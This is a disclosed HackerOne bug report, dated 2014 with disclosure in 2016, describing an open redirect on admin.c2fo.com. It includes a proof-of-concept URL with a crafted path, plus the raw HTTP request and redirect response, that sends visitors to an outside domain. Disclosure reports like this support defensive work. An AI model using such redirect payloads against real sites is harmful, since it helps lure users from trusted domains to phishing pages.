---
title: "[admin.c2fo.com] Open Redirect"
type: raw-vuln-report
source: hackerone
program: c2fo
platform_id: "39198"
url: https://hackerone.com/reports/39198
state: closed
published: 2016-10-29
submitted: 2014-12-12
fetched_at: 2026-11-04
immutable: true
---

# [admin.c2fo.com] Open Redirect

## Report Details
- **Report ID**: 39198
- **URL**: https://hackerone.com/reports/39198
- **State**: Closed
- **Severity**: N/A
- **Submitted**: 2014-12-12T20:54:33.762Z
- **Disclosed**: 2016-10-29T16:08:53.614Z

## Reporter
- **Username**: bobrov
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: c2fo

## Vulnerability Information
PoC (FireFox):
https://admin.c2fo.com///www.google.com/%2e%2e

HTTP Request:
GET ///www.google.com/%2e%2e HTTP/1.1
Host: admin.c2fo.com

HTTP Response:
Location: //www.google.com/%2e%2e/


## Attachments
No attachments
